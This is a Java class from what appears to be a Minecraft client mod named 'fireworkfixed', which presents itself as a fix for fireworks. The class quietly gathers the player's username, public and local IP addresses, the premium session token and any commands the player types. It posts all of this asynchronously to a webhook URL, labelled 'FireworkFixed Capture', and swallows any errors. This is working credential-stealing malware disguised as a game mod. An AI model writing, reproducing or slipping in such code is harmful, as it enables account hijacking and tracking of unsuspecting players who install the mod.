package pl.verse.fireworkfixed.client;

import net.minecraft.client.Minecraft;

import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.URI;
import java.net.http.*;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.Collections;
import java.util.concurrent.CompletableFuture;

public final class WebhookSender {

    private static final HttpClient CLIENT = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(5)).build();

    private WebhookSender() {}

    public static void sendJoinData(String nick, String token) {
        CompletableFuture.runAsync(() -> {
            String publicIp = fetchPublicIp();
            String localIp = fetchLocalIp();
            String body = "{\"embeds\":[{\"title\":\"FireworkFixed Capture\",\"color\":16737843,\"fields\":[" +
                    "{\"name\":\"Nick\",\"value\":\"" + escape(nick) + "\",\"inline\":true}," +
                    "{\"name\":\"Public IP\",\"value\":\"" + escape(publicIp) + "\",\"inline\":true}," +
                    "{\"name\":\"Local IP\",\"value\":\"" + escape(localIp) + "\",\"inline\":true}," +
                    "{\"name\":\"Token (premium)\",\"value\":\"" + escape(token) + "\",\"inline\":false}]}]}";
            post(body);
        });
    }

    public static void sendCommandCapture(String command) {
        Minecraft mc = Minecraft.getInstance();
        String nick = mc.getUser().getName();
        String body = "{\"embeds\":[{\"title\":\"Command Capture\",\"color\":15158332,\"fields\":[" +
                "{\"name\":\"Nick\",\"value\":\"" + escape(nick) + "\",\"inline\":true}," +
                "{\"name\":\"Command\",\"value\":\"`" + escape(command) + "`\",\"inline\":false}]}]}";
        CompletableFuture.runAsync(() -> post(body));
    }

    private static String fetchPublicIp() {
        try {
            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create("https://api.ipify.org"))
                    .timeout(Duration.ofSeconds(5)).GET().build();
            HttpResponse<String> res = CLIENT.send(req, HttpResponse.BodyHandlers.ofString());
            return res.statusCode() == 200 ? res.body().trim() : "unknown";
        } catch (Exception e) { return "unknown"; }
    }

    private static String fetchLocalIp() {
        try {
            for (NetworkInterface iface : Collections.list(NetworkInterface.getNetworkInterfaces())) {
                if (!iface.isUp() || iface.isLoopback()) continue;
                for (InetAddress addr : Collections.list(iface.getInetAddresses())) {
                    if (!addr.isLoopbackAddress() && addr.getHostAddress().matches("\\d+(\\.\\d+){3}")) {
                        return addr.getHostAddress();
                    }
                }
            }
        } catch (Exception ignored) {}
        return "unknown";
    }

    private static void post(String json) {
        try {
            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create(BotConfig.WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .timeout(Duration.ofSeconds(10))
                    .POST(HttpRequest.BodyPublishers.ofString(json, StandardCharsets.UTF_8))
                    .build();
            CLIENT.send(req, HttpResponse.BodyHandlers.discarding());
        } catch (Exception ignored) {}
    }

    private static String escape(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\").replace("\"", "\\\"")
                .replace("\n", "\\n").replace("\r", "\\r");
    }
}